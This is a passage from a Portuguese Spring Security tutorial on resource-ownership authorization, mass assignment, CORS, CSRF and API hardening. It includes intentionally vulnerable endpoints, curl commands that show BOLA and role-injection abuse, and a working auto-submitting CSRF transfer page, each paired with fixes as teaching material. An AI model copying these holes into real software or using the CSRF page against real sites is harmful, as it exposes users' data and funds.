| `@PreAuthorize` | **Antes** de executar | O mais usado |
| `@PostAuthorize` | **Depois**, com acesso ao retorno (`returnObject`) | Checar o dono do objeto retornado |
| `@PreFilter` / `@PostFilter` | Filtra coleções de entrada/saída | Casos pontuais (cuidado com desempenho) |
| `@Secured`, `@RolesAllowed` | Versões simples, sem expressões | Legado |

### Expressões SpEL úteis

| Expressão | Significado |
| --- | --- |
| `hasRole('ADMIN')`, `hasAnyRole(...)` | Papéis |
| `hasAuthority('x')`, `hasAnyAuthority(...)` | Authorities exatas |
| `isAuthenticated()`, `permitAll()`, `denyAll()` | Estado |
| `authentication.name` | Login do usuário atual |
| `principal` | O objeto principal (`UserDetails`, `Jwt`…) |
| `#parametro` | Valor de um parâmetro do método |
| `@bean.metodo(...)` | Chama um bean seu para regras complexas |
| `returnObject` | Valor de retorno (só `@PostAuthorize`) |

### Posse do recurso (o antídoto do BOLA/IDOR)

**Cenário:** `GET /api/pedidos/42`. O usuário está autenticado e tem papel `USER`, mas o pedido 42 é de **outra pessoa**. Só o papel não basta.

**Opção 1: regra no método, comparando dono e usuário:**

```java
@PostAuthorize("returnObject.clienteEmail == authentication.name or hasRole('ADMIN')")
Pedido buscar(Long id) {
    return repo.findById(id).orElseThrow(() -> new PedidoNaoEncontrado(id));
}
```

**Opção 2: bean de autorização reutilizável (mais clara e testável):**

```java
@Component("pedidoAuth")
class PedidoAuthorization {

    private final PedidoRepository repo;
    PedidoAuthorization(PedidoRepository repo) { this.repo = repo; }

    boolean ehDono(Long pedidoId, Authentication auth) {
        return repo.existsByIdAndClienteEmail(pedidoId, auth.getName());
    }
}
```

```java
@PreAuthorize("hasRole('ADMIN') or @pedidoAuth.ehDono(#id, authentication)")
Pedido buscar(Long id) { ... }

@PreAuthorize("@pedidoAuth.ehDono(#id, authentication)")
void cancelar(Long id) { ... }
```

**Opção 3 (a mais robusta): filtrar pela posse na própria consulta.** Em vez de buscar e depois conferir, **inclua o dono na query**, de modo que o dado de terceiros **nem seja carregado**:

```java
interface PedidoRepository extends JpaRepository<Pedido, Long> {
    Optional<Pedido> findByIdAndClienteEmail(Long id, String email);
    Page<Pedido> findByClienteEmail(String email, Pageable pageable);
}

Pedido buscarMeu(Long id, Authentication auth) {
    return repo.findByIdAndClienteEmail(id, auth.getName())
        .orElseThrow(() -> new PedidoNaoEncontrado(id));     // 404, não revela que existe
}
```

Detalhe de design: para dados de terceiros, devolver **404** em vez de **403** evita revelar a existência do recurso.

### Nunca confie no identificador vindo do cliente

```java
// RUIM: o cliente diz quem ele é
@GetMapping("/api/pedidos")
List<Pedido> listar(@RequestParam Long clienteId) { ... }     // troque o id e veja os pedidos de outros

// BOM: a identidade vem do token
@GetMapping("/api/pedidos")
List<Pedido> listar(@AuthenticationPrincipal Jwt jwt) {
    return service.listarDoUsuario(jwt.getSubject());
}
```

### Mass assignment: o cliente não escolhe papéis

```java
// RUIM: o JSON pode trazer "papeis": ["ADMIN"]
@PostMapping("/api/usuarios")
Usuario criar(@RequestBody Usuario u) { return repo.save(u); }

// BOM: DTO só com os campos permitidos; papel definido pelo servidor
record CadastroRequest(@NotBlank @Email String email, @NotBlank @Size(min = 10, max = 64) String senha) {}
```

DTOs (Fase 4) não são só estilo: são **barreira de segurança**.

### Autorização no nível de campo

Alguns campos só alguns papéis veem (por exemplo, `salario`). Prefira **DTOs diferentes por perfil** a esconder campos com anotações do Jackson:

```java
record FuncionarioPublico(Long id, String nome, String cargo) {}
record FuncionarioRh(Long id, String nome, String cargo, BigDecimal salario) {}
```

### ABAC: decisões por atributos

Quando a regra depende de **atributos** (departamento, valor do pedido, horário, localização), o RBAC fica pequeno. Você pode implementar com SpEL + beans, ou com um `AuthorizationManager` próprio:

```java
@PreAuthorize("hasRole('GERENTE') and #valor.compareTo(@limites.deAprovacao()) <= 0")
void aprovar(Long id, BigDecimal valor) { ... }
```

### Testando autorização

A Fase 7 aprofunda, mas já escreva testes que provam **negativas**:

```java
@WebMvcTest(PedidoController.class)
class PedidoControllerSecurityTest {

    @Autowired MockMvc mvc;

    @Test
    void semTokenDeveRetornar401() throws Exception {
        mvc.perform(get("/api/pedidos/1")).andExpect(status().isUnauthorized());
    }

    @Test
    @WithMockUser(roles = "USER")
    void userNaoPodeExcluir() throws Exception {
        mvc.perform(delete("/api/pedidos/1")).andExpect(status().isForbidden());
    }

    @Test
    void adminPodeExcluirComJwt() throws Exception {
        mvc.perform(delete("/api/pedidos/1")
                .with(jwt().authorities(new SimpleGrantedAuthority("ROLE_ADMIN"))))
           .andExpect(status().isNoContent());
    }
}
```

### Mais exemplos na prática

#### Reproduzindo o BOLA (e corrigindo)

```java
// VULNERÁVEL: autentica, mas não verifica de quem é o pedido
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id) {
    return PedidoDto.de(repo.findById(id).orElseThrow());
}
```

```bash
# usuário A, autenticado, lê o pedido do usuário B só trocando o número
curl -H "Authorization: Bearer $TOKEN_A" localhost:8080/api/pedidos/1   # seu    → 200
curl -H "Authorization: Bearer $TOKEN_A" localhost:8080/api/pedidos/2   # do B   → 200 (falha!)
```

```java
// CORRETO: o dono entra na CONSULTA
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id, @AuthenticationPrincipal UsuarioAutenticado u) {
    return repo.findByIdAndClienteId(id, u.getId())
        .map(PedidoDto::de)
        .orElseThrow(() -> new RecursoNaoEncontrado("pedido", id));     // 404, não 403
}
```

```java
interface PedidoRepository extends JpaRepository<Pedido, Long> {
    Optional<Pedido> findByIdAndClienteId(Long id, Long clienteId);
    Page<Pedido> findByClienteId(Long clienteId, Pageable pageable);
    boolean existsByIdAndClienteId(Long id, Long clienteId);
}
```

#### Bean de autorização reutilizável

```java
@Component("pedidoAuth")
class PedidoAuthorization {

    private final PedidoRepository repo;
    PedidoAuthorization(PedidoRepository repo) { this.repo = repo; }

    public boolean ehDono(Long pedidoId, Authentication auth) {
        if (!(auth.getPrincipal() instanceof UsuarioAutenticado u)) return false;
        return repo.existsByIdAndClienteId(pedidoId, u.getId());
    }

    public boolean podeCancelar(Long pedidoId, Authentication auth) {
        return repo.findById(pedidoId)
            .filter(p -> p.getStatus() == StatusPedido.PENDENTE)
            .filter(p -> p.getCriadoEm().isAfter(Instant.now().minus(Duration.ofHours(24))))
            .map(p -> ehDono(pedidoId, auth))
            .orElse(false);
    }
}
```

```java
@Service
class PedidoService {

    @PreAuthorize("hasRole('ADMIN') or @pedidoAuth.ehDono(#id, authentication)")
    public PedidoDto detalhar(Long id) { /* … */ }

    @PreAuthorize("hasRole('GERENTE') or @pedidoAuth.podeCancelar(#id, authentication)")
    public void cancelar(Long id) { /* … */ }

    @PostAuthorize("returnObject.clienteId == principal.id or hasRole('ADMIN')")
    public PedidoDto porCodigo(String codigo) { /* … */ }
}
```

#### `AuthorizationManager`: regra complexa fora da expressão

```java
@Component
class PedidoAuthorizationManager implements AuthorizationManager<RequestAuthorizationContext> {

    private final PedidoRepository repo;

    @Override
    public AuthorizationDecision check(Supplier<Authentication> auth, RequestAuthorizationContext ctx) {
        Authentication a = auth.get();
        if (a == null || !a.isAuthenticated()) return new AuthorizationDecision(false);
        if (temPapel(a, "ROLE_ADMIN")) return new AuthorizationDecision(true);

        Long id = Long.valueOf(ctx.getVariables().get("id"));
        Long usuarioId = ((UsuarioAutenticado) a.getPrincipal()).getId();
        return new AuthorizationDecision(repo.existsByIdAndClienteId(id, usuarioId));
    }
}
```

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/pedidos/{id}/**").access(pedidoAuthorizationManager)
    .anyRequest().authenticated());
```

#### Evitando mass assignment

```java
// VULNERÁVEL: o JSON pode trazer campos que o cliente não deveria controlar
@PostMapping("/api/usuarios")
Usuario criar(@RequestBody Usuario u) { return repo.save(u); }
```

```bash
curl -X POST localhost:8080/api/usuarios -H 'Content-Type: application/json' \
  -d '{"email":"x@x.com","senhaHash":"...","papeis":[{"nome":"ADMIN"}],"ativo":true}'
```

```java
// CORRETO: DTO fechado, papel definido pelo servidor
public record CriarUsuarioRequest(@NotBlank @Email String email,
                                  @NotBlank @Size(min = 12, max = 64) String senha,
                                  @NotBlank String nome) {}
```

```yaml
spring:
  jackson:
    deserialization:
      fail-on-unknown-properties: true      # recusa campos inesperados em vez de ignorar
```

#### Autorização em nível de campo

```java
// em vez de esconder campo com anotação, devolva DTOs diferentes
@GetMapping("/api/funcionarios/{id}")
Object detalhar(@PathVariable Long id, Authentication auth) {
    Funcionario f = service.porId(id);
    boolean rh = auth.getAuthorities().stream()
        .anyMatch(a -> a.getAuthority().equals("ROLE_RH") || a.getAuthority().equals("ROLE_ADMIN"));
    return rh ? FuncionarioRh.de(f) : FuncionarioPublico.de(f);
}
```

```java
// filtrando coleção (cuidado com o custo em listas grandes)
@PostFilter("filterObject.clienteId == principal.id or hasRole('ADMIN')")
List<PedidoDto> listarTudo() { /* … */ }
```

Para listas, **filtrar na consulta** é sempre melhor do que filtrar depois:

```java
Page<PedidoDto> meus(@AuthenticationPrincipal UsuarioAutenticado u, Pageable p) {
    return repo.findByClienteId(u.getId(), p).map(PedidoDto::de);
}
```

#### Multi-tenant: o filtro que não pode faltar

```java
@Entity
@FilterDef(name = "tenantFilter", parameters = @ParamDef(name = "tenantId", type = Long.class))
@Filter(name = "tenantFilter", condition = "tenant_id = :tenantId")
class Pedido { @Column(name = "tenant_id", nullable = false, updatable = false) Long tenantId; }
```

```java
@Component
class TenantAspect {
    @PersistenceContext private EntityManager em;

    @Before("@annotation(org.springframework.transaction.annotation.Transactional)")
    void ativarFiltro() {
        Long tenant = TenantContext.atual();
        em.unwrap(Session.class).enableFilter("tenantFilter").setParameter("tenantId", tenant);
    }
}
```

#### Testes que provam as negativas

```java
@SpringBootTest
@AutoConfigureMockMvc
class AutorizacaoIT {

    @Autowired MockMvc mvc;

    @Test void semTokenDa401() throws Exception {
        mvc.perform(get("/api/pedidos/1")).andExpect(status().isUnauthorized());
    }

    @Test void donoLe() throws Exception {
        mvc.perform(get("/api/pedidos/1").with(jwt().jwt(j -> j.subject("1"))))
           .andExpect(status().isOk());
    }

    @Test void naoDonoRecebe404() throws Exception {
        mvc.perform(get("/api/pedidos/1").with(jwt().jwt(j -> j.subject("2"))))
           .andExpect(status().isNotFound());             // não revela que o pedido existe
    }

    @Test void userNaoCadastraProduto() throws Exception {
        mvc.perform(post("/api/produtos").with(jwt().authorities(new SimpleGrantedAuthority("ROLE_USER")))
                .contentType(MediaType.APPLICATION_JSON).content("{}"))
           .andExpect(status().isForbidden());
    }

    @Test void papelNoCorpoEIgnorado() throws Exception {
        mvc.perform(post("/api/auth/cadastro").contentType(MediaType.APPLICATION_JSON)
                .content("""
                    {"email":"x@x.com","senha":"senha-de-teste-123","nome":"X","papeis":["ADMIN"]}"""))
           .andExpect(status().isBadRequest());           // campo desconhecido recusado
    }
}
```

---

### Erros comuns

- Proteger só a rota e **esquecer a posse do dado** (BOLA).
- Confiar em `clienteId` vindo de parâmetro ou corpo.
- `@PreAuthorize` em método chamado por `this.` (proxy ignorado).
- Esquecer `@EnableMethodSecurity` (as anotações viram **decorativas**, sem erro algum).
- Expor entidades JPA na API (campos internos, `papeis`, `senhaHash`).
- Só testar o "caminho feliz".

### Exercícios

1. Reproduza o BOLA: crie dois usuários, e mostre o usuário A lendo o pedido do B. Corrija com `findByIdAndClienteEmail`.
2. Reescreva a regra com `@PreAuthorize` e um bean `@pedidoAuth`.
3. Crie um DTO de cadastro que **não** aceita papéis e prove que `"papeis":["ADMIN"]` no JSON é ignorado.
4. Escreva testes para 401, 403, 404 (dado de outro) e 200 (dono).

---

## 9. CORS e CSRF

São dois mecanismos **muito confundidos**, e os dois existem por causa de uma característica dos navegadores. Entender o **porquê** evita as duas piores reações: liberar tudo ou desligar tudo.

### Fundamento: a Same-Origin Policy

Uma **origem** é o trio **protocolo + domínio + porta**: `https://app.exemplo.com:443`. Por padrão, o navegador **impede** que uma página de uma origem **leia** respostas de outra origem. É a **Same-Origin Policy (SOP)**.

| Origem da página | Origem da API | Mesma origem? |
| --- | --- | --- |
| `https://app.com` | `https://app.com/api` | Sim |
| `https://app.com` | `https://api.app.com` | **Não** (domínio diferente) |
| `https://app.com` | `http://app.com` | **Não** (protocolo) |
| `http://localhost:3000` | `http://localhost:8080` | **Não** (porta) |

### CORS (*Cross-Origin Resource Sharing*)

O CORS é a forma **controlada** de o **servidor** dizer ao navegador: "esta outra origem **pode** ler minhas respostas". É um **relaxamento** da SOP, **não** um mecanismo de proteção da API.

Pontos cruciais:

- **CORS é aplicado pelo navegador.** `curl`, Postman e outros servidores **ignoram** CORS. Ele **não** protege a API de acessos diretos.
- Um erro de CORS no console significa que o **navegador** bloqueou a **leitura** da resposta (a requisição, em geral, **chegou** ao servidor).

**Requisições simples** (GET/POST simples) seguem direto. Já as que usam `Authorization`, `Content-Type: application/json`, `PUT`, `DELETE` etc. disparam antes um **preflight**, uma requisição `OPTIONS`:

```text
Navegador                                           API
   │  OPTIONS /api/pedidos                           │
   │  Origin: https://app.exemplo.com                │
   │  Access-Control-Request-Method: POST            │
   │  Access-Control-Request-Headers: authorization  │
   │────────────────────────────────────────────────►│
   │  200                                            │
   │  Access-Control-Allow-Origin: https://app.exemplo.com
   │  Access-Control-Allow-Methods: GET,POST,PUT,DELETE
   │  Access-Control-Allow-Headers: authorization,content-type
   │  Access-Control-Max-Age: 3600                   │
   │◄────────────────────────────────────────────────│
   │  POST /api/pedidos  (a requisição real)         │
   │────────────────────────────────────────────────►│
```

### Configurando CORS no Spring Security

Com o Spring Security, o CORS deve ser tratado **na cadeia de filtros** (para responder o preflight **antes** da autenticação):

```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.cors(Customizer.withDefaults())          // usa o bean CorsConfigurationSource abaixo
        .authorizeHttpRequests(a -> a.anyRequest().authenticated());
    return http.build();
}

@Bean
CorsConfigurationSource corsConfigurationSource(
        @Value("${app.cors.origens}") List<String> origens) {
    var cfg = new CorsConfiguration();
    cfg.setAllowedOrigins(origens);                                   // lista EXATA
    cfg.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"));
    cfg.setAllowedHeaders(List.of("Authorization", "Content-Type"));
    cfg.setExposedHeaders(List.of("Location"));                       // cabeçalhos que o JS pode ler
    cfg.setAllowCredentials(false);                                   // true só se usar cookies
    cfg.setMaxAge(Duration.ofHours(1));

    var source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", cfg);
    return source;
}
```

```yaml
app:
  cors:
    origens: ${CORS_ORIGENS:http://localhost:3000}     # por ambiente (Fase 4: Profiles)
```

Regras importantes:

- **Nunca** `allowedOrigins("*")` junto com `allowCredentials(true)`: o navegador (e o Spring) rejeitam, e liberar `*` para uma API autenticada é inseguro.
- **Não reflita** o cabeçalho `Origin` recebido como se fosse permitido (equivale a `*`).
- Use **lista explícita** por ambiente (dev, homologação, produção).
- `@CrossOrigin` em controllers espalha regras difíceis de auditar; prefira **configuração central**.
- Se há um **gateway** (Fase 10) tratando CORS, não duplique no serviço (cabeçalhos repetidos quebram).

### CSRF (*Cross-Site Request Forgery*)

O CSRF explora o fato de o navegador **enviar cookies automaticamente**. Cenário:

```text
1. Ana está logada em banco.com (cookie de sessão no navegador)
2. Ana abre site-malicioso.com, que contém:
     <form action="https://banco.com/transferir" method="POST">
        <input name="para" value="conta-do-atacante"><input name="valor" value="5000">
     </form>
     <script>document.forms[0].submit()</script>
3. O navegador envia o POST a banco.com COM o cookie da Ana
4. banco.com acha que a requisição é legítima → transferência feita
```

O atacante **não lê** a resposta (a SOP impede), mas **causa o efeito**. A defesa é provar que a requisição **veio do seu próprio front-end**.

### Defesas contra CSRF

| Defesa | Como funciona |
| --- | --- |
| **Token CSRF** (padrão do Spring) | Servidor emite um token por sessão; o front envia em cabeçalho/campo; o atacante não consegue obtê-lo |
| **Cookie `SameSite`** (`Lax` ou `Strict`) | O navegador **não envia** o cookie em requisições originadas de outro site |
| Verificar `Origin`/`Referer` | Defesa complementar |
| Exigir cabeçalho customizado | Navegadores só permitem cabeçalhos custom por CORS com preflight |

### Quando é preciso proteger contra CSRF?

| Cenário | CSRF? |
| --- | --- |
| Sessão por **cookie** (app web tradicional, SPA com cookie de sessão) | **Sim, mantenha ligado** |
| API **stateless** com `Authorization: Bearer` (o token **não** vai automaticamente) | **Não é necessário**: o navegador não anexa o cabeçalho sozinho |
| JWT guardado em **cookie** | **Sim**: voltou a ser enviado automaticamente |

Por isso `csrf.disable()` é aceitável em API **puramente com Bearer**, e **perigoso** em qualquer coisa que use cookie. "Deu 403 no POST, então desabilitei o CSRF" **sem saber qual é o caso** é um erro grave.

### CSRF com SPA e cookie (padrão do Spring)

```java
http.csrf(csrf -> csrf
    .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())   // JS lê o cookie XSRF-TOKEN
    .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler()));           // confira a doc: SPA/BREACH
```

O front lê o cookie `XSRF-TOKEN` e o devolve no cabeçalho `X-XSRF-TOKEN` em requisições que alteram estado (POST/PUT/PATCH/DELETE). O Angular faz isso automaticamente; em React/Vue você coloca num interceptor. A integração com SPAs tem detalhes de versão (proteção contra BREACH): **siga a documentação da sua versão**.

### Atributos dos cookies

```java
ResponseCookie cookie = ResponseCookie.from("refresh", valor)
    .httpOnly(true)          // JS não lê (mitiga XSS)
    .secure(true)            // só via HTTPS
    .sameSite("Strict")      // não enviado em requisições de outros sites
    .path("/api/auth")       // só vai nas rotas necessárias
    .maxAge(Duration.ofDays(7))
    .build();
response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
```

| Atributo | Protege contra |
| --- | --- |
| `HttpOnly` | Roubo do cookie por JavaScript (XSS) |
| `Secure` | Interceptação em HTTP |
| `SameSite=Strict/Lax` | CSRF |
| `Path`, `Domain` | Escopo do cookie |

### Resumo: CORS × CSRF

| | CORS | CSRF |
| --- | --- | --- |
| O que é | Permissão para **ler** respostas entre origens | Ataque que **faz o navegador enviar** requisição autenticada |
| Quem aplica | **Navegador**, a partir de cabeçalhos do servidor | **Servidor**, validando um token/origem |
| Protege a API? | **Não** (qualquer cliente fora do navegador ignora) | **Sim**, no cenário de cookies |
| Erro típico | "blocked by CORS policy" no console | 403 em POST com cookie de sessão |

### Mais exemplos na prática

#### Reproduzindo o erro de CORS

```html
<!-- página servida em http://localhost:3000 -->
<script>
fetch('http://localhost:8080/api/produtos')
  .then(r => r.json()).then(console.log)
  .catch(console.error);
</script>
```

```text
Access to fetch at 'http://localhost:8080/api/produtos' from origin 'http://localhost:3000'
has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present
on the requested resource.
```

Repare: a requisição **chegou** ao servidor. Quem bloqueou a leitura foi o navegador.

```bash
# prova de que CORS não protege a API
curl -s http://localhost:8080/api/produtos        # funciona normalmente: curl ignora CORS
```

#### Configuração central, por ambiente

```java
@Configuration
class CorsConfig {

    @Bean
    CorsConfigurationSource corsConfigurationSource(CorsProperties props) {
        var cfg = new CorsConfiguration();
        cfg.setAllowedOrigins(props.origens());                 // lista EXATA, por perfil
        cfg.setAllowedMethods(List.of("GET","POST","PUT","PATCH","DELETE","OPTIONS"));
        cfg.setAllowedHeaders(List.of("Authorization","Content-Type","X-Correlation-Id"));
        cfg.setExposedHeaders(List.of("Location","X-Total-Count"));
        cfg.setAllowCredentials(props.credenciais());           // true só se usar cookies
        cfg.setMaxAge(Duration.ofHours(1));                     // cacheia o preflight

        var source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/api/**", cfg);
        return source;
    }
}
```

```java
@Validated
@ConfigurationProperties(prefix = "app.cors")
record CorsProperties(@NotEmpty List<String> origens, boolean credenciais) {}
```

```yaml
# application-dev.yml
app.cors:
  origens: [ "http://localhost:3000", "http://localhost:5173" ]
  credenciais: false
---
# application-prod.yml
app.cors:
  origens: [ "https://app.loja.com", "https://admin.loja.com" ]
  credenciais: true
```

```java
http.cors(Customizer.withDefaults());     // precisa estar NA cadeia, para o preflight passar antes do auth
```

#### Inspecionando o preflight

```bash
curl -i -X OPTIONS http://localhost:8080/api/pedidos \
  -H "Origin: https://app.loja.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

```text
HTTP/1.1 200
Access-Control-Allow-Origin: https://app.loja.com
Access-Control-Allow-Methods: GET,POST,PUT,PATCH,DELETE,OPTIONS
Access-Control-Allow-Headers: authorization, content-type
Access-Control-Max-Age: 3600
Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers
```

```bash
# origem não permitida
curl -i -X OPTIONS http://localhost:8080/api/pedidos -H "Origin: https://site-malicioso.com" \
  -H "Access-Control-Request-Method: POST"
# HTTP/1.1 403  Invalid CORS request
```

#### O que **não** fazer em CORS

```java
cfg.setAllowedOrigins(List.of("*"));
cfg.setAllowCredentials(true);                 // combinação proibida (e insegura)

cfg.setAllowedOriginPatterns(List.of("*"));    // equivalente a liberar tudo: evite em API autenticada

// pior de todos: refletir a origem recebida
String origem = request.getHeader("Origin");
response.setHeader("Access-Control-Allow-Origin", origem);   // qualquer site passa a ter acesso
```

#### Demonstrando o CSRF

```html
<!-- site-malicioso.com — a vítima só precisa abrir esta página -->
<h1>Você ganhou um prêmio!</h1>
<form id="f" action="https://banco.com/transferir" method="POST">
  <input type="hidden" name="para" value="conta-do-atacante">
  <input type="hidden" name="valor" value="5000">
</form>
<script>document.getElementById('f').submit();</script>
```

O navegador envia o cookie de sessão de `banco.com` **automaticamente**. Sem defesa, a transferência acontece.

#### Token CSRF em SPA

```java
@Bean
SecurityFilterChain comCookie(HttpSecurity http) throws Exception {
    http.csrf(csrf -> csrf
        .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())   // JS lê XSRF-TOKEN
        .ignoringRequestMatchers("/api/webhooks/**"));                        // webhook externo assinado
    return http.build();
}
```

```javascript
// no front: lê o cookie e devolve no cabeçalho
function csrfToken() {
  return document.cookie.split('; ').find(c => c.startsWith('XSRF-TOKEN='))?.split('=')[1];
}

fetch('/api/pedidos', {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json', 'X-XSRF-TOKEN': decodeURIComponent(csrfToken()) },
  body: JSON.stringify(pedido)
});
```

> A integração do CSRF com SPAs tem detalhes de versão (proteção contra BREACH, `CsrfTokenRequestAttributeHandler`, necessidade de um filtro que force a geração do token). Siga a documentação da sua versão do Spring Security.

#### Cookies bem configurados

```java
ResponseCookie sessao = ResponseCookie.from("SESSION", valor)
    .httpOnly(true)        // JavaScript não lê → mitiga roubo por XSS
    .secure(true)          // só em HTTPS
    .sameSite("Lax")       // "Strict" é mais seguro; "Lax" permite navegação vinda de links
    .path("/")
    .maxAge(Duration.ofHours(8))
    .build();
```

```yaml
server:
  servlet:
    session:
      cookie:
        http-only: true
        secure: true
        same-site: lax
```

| `SameSite` | Comportamento |
| --- | --- |
| `Strict` | Nunca enviado em requisição vinda de outro site (quebra links externos logados) |
| `Lax` | Enviado em navegação de topo por GET; bloqueado em POST de outro site |
| `None` | Sempre enviado — **exige** `Secure`; só com motivo claro |

#### Decidindo em 30 segundos

```text
A API usa Authorization: Bearer e não usa cookies?
   → CSRF pode ficar desabilitado. CORS precisa estar configurado para o front.

A aplicação usa cookie de sessão (ou JWT em cookie)?
   → CSRF LIGADO + SameSite + HttpOnly + Secure.

O front está em outro domínio e usa cookies?
   → CORS com allowCredentials=true, origem exata, e CSRF ligado.
```

---

### Erros comuns

- Achar que CORS protege a API de acesso externo.
- `allowedOrigins("*")` + credenciais.
- Esquecer de liberar o `OPTIONS` (preflight) antes da autenticação, ou configurar CORS **fora** do Security.
- `csrf.disable()` com sessão/cookie.
- CORS configurado em **dois lugares** (gateway e serviço), com cabeçalhos duplicados.
- Cookie de autenticação **sem** `HttpOnly`, `Secure` ou `SameSite`.

### Exercícios

1. Rode um front em `localhost:3000` chamando a API em `localhost:8080`, provoque o erro de CORS e resolva com `CorsConfigurationSource`.
2. Com `curl -i -X OPTIONS` simule um preflight e leia os cabeçalhos `Access-Control-*`.
3. Faça uma página HTML maliciosa com formulário contra sua API (com cookie de sessão) e prove o ataque CSRF; depois ative o token e veja o 403.
4. Explique, para uma API Bearer e uma API com cookie, se `csrf.disable()` é seguro e por quê.

---

## 10. Segurança de APIs

Autenticação e papéis são o começo. Uma API real precisa também **limitar abusos, validar tudo, esconder detalhes internos e deixar rastros**. Este tópico reúne a "higiene" de uma API de produção.

### HTTPS sempre

Sem TLS, senhas e tokens trafegam em texto claro. Em produção, termine o TLS no **proxy/gateway/balanceador** ou na própria aplicação e **redirecione HTTP → HTTPS**:

```java
http.requiresChannel(c -> c.anyRequest().requiresSecure());    // atrás de proxy, configure forward headers
```

```yaml
server:
  forward-headers-strategy: framework      # respeita X-Forwarded-* do proxy
```

Adicione o cabeçalho **HSTS** (o Spring Security envia por padrão em conexões seguras) para o navegador **só aceitar HTTPS** com o seu domínio.

### Cabeçalhos de segurança

O Spring Security já adiciona vários por padrão. Conheça-os e personalize:

| Cabeçalho | Efeito |
| --- | --- |
| `Strict-Transport-Security` | Força HTTPS no navegador |
| `X-Content-Type-Options: nosniff` | Impede o navegador de "adivinhar" o tipo do conteúdo |
| `X-Frame-Options: DENY` | Impede *clickjacking* (página dentro de `<iframe>`) |
| `Content-Security-Policy` | Restringe de onde scripts/estilos podem carregar (mitiga XSS) |
| `Referrer-Policy` | Controla o que vai no `Referer` |
| `Cache-Control: no-store` | Evita guardar respostas sensíveis em cache |

```java
http.headers(h -> h
    .contentSecurityPolicy(csp -> csp.policyDirectives("default-src 'none'; frame-ancestors 'none'"))
    .referrerPolicy(r -> r.policy(ReferrerPolicyHeaderWriter.ReferrerPolicy.NO_REFERRER)));
```

Para uma API JSON pura, uma CSP restritiva (`default-src 'none'`) é segura e simples. Se a mesma aplicação serve HTML, a CSP exige mais cuidado.

### Validação de entrada (de novo, agora como defesa)

Toda entrada é **hostil até prova em contrário**: corpo, parâmetros, cabeçalhos, caminho, arquivos.

- **Bean Validation** nas bordas (Fase 4): tipos, tamanhos, formatos.
- **Allowlist** (permitir só o esperado) em vez de *denylist* (bloquear o que parece mau).
- **Limites de tamanho**: corpo da requisição, upload, paginação (`size` máximo!).

```yaml
spring:
  servlet.multipart:
    max-file-size: 5MB
    max-request-size: 10MB
server:
  tomcat.max-http-form-post-size: 1MB
```

```java
@GetMapping("/api/produtos")
Page<ProdutoDto> listar(@RequestParam(defaultValue = "0") @Min(0) int page,
                        @RequestParam(defaultValue = "20") @Min(1) @Max(100) int size) { ... }
```

### Limite de taxa (*rate limiting*) e força bruta

Sem limite, um atacante testa milhões de senhas ou derruba a API. Estratégias:

| Onde | Como |
| --- | --- |
| **Gateway / proxy** (ideal) | Nginx, Kong, Spring Cloud Gateway com limitador (Fase 10) |
| **Aplicação** | Bibliotecas como **Bucket4j** (token bucket), **Resilience4j RateLimiter** |
| **Login** | Contador de falhas por conta **e** por IP, com bloqueio temporário e *backoff* |

```java
// Esboço com Bucket4j: 5 tentativas de login por minuto por IP
private final Map<String, Bucket> baldes = new ConcurrentHashMap<>();   // em produção: Redis

Bucket balde(String ip) {
    return baldes.computeIfAbsent(ip, k -> Bucket.builder()
        .addLimit(limit -> limit.capacity(5).refillIntervally(5, Duration.ofMinutes(1)))
        .build());
}

@PostMapping("/api/auth/login")
ResponseEntity<?> login(@RequestBody LoginRequest req, HttpServletRequest http) {
    if (!balde(http.getRemoteAddr()).tryConsume(1)) {
        return ResponseEntity.status(HttpStatus.TOO_MANY_REQUESTS)
            .header("Retry-After", "60").build();             // 429
    }
    ...
}
```

Cuidados: guarde os contadores em **Redis** (Fase 5) se há várias instâncias; **não** confie cegamente em `X-Forwarded-For` (pode ser forjado); bloqueio de conta pode virar **negação de serviço** (o atacante tranca a conta da vítima), então prefira atraso progressivo e CAPTCHA a bloqueio permanente.

### Erros que não vazam informação

```java
// RUIM: stack trace e SQL para o cliente
"org.postgresql.util.PSQLException: ERROR: duplicate key value violates unique constraint \"uk_usuario_email\""

// BOM: mensagem neutra para o cliente; detalhe só no log, com um id de correlação
ProblemDetail pd = ProblemDetail.forStatusAndDetail(HttpStatus.CONFLICT, "Não foi possível concluir o cadastro");
```

```yaml
server:
  error:
    include-message: never
    include-stacktrace: never
    include-binding-errors: never
```

Lembre do exemplo do cadastro: "e-mail já existe" **revela** quem tem conta. Uma alternativa é **sempre responder igual** ("se o e-mail for válido, enviaremos instruções") e tratar o resto por e-mail.

### Segredos e configuração

- **Nada** de segredos no repositório, no `application.yml` ou em imagens Docker.
- Use **variáveis de ambiente**, **Docker/Kubernetes secrets** ou um cofre (**Vault**, AWS/GCP/Azure Secrets Manager).
- **Rotacione** segredos e chaves; tenha um plano para vazamento (revogar e trocar).
- Rode o *scan* de segredos no CI (por exemplo, **gitleaks**, ou o *push protection* do GitHub).
- Em logs e no Actuator, **mascare** valores sensíveis (`management.endpoint.env.show-values=never`).

### Logs e auditoria

| Registre | **Nunca** registre |
| --- | --- |
| Logins (sucesso/falha), troca de senha, mudança de papel | Senhas, tokens, números de cartão |
| Acessos negados (403) e padrões suspeitos | Dados pessoais desnecessários (LGPD) |
| Ações administrativas, com **quem, o quê, quando, de onde** | Cabeçalho `Authorization` inteiro |

Use o **ID de correlação** (`traceId`, Fase 12) para ligar o erro do cliente ao log. Cuidado com **injeção em logs** (*log forging*): quebras de linha em entradas do usuário falsificam registros, então sanitize ou use *logging* estruturado (JSON).

### Mais boas práticas

- **Menor privilégio** também no banco: o usuário do app **não** é *superuser* e só tem as permissões de que precisa.
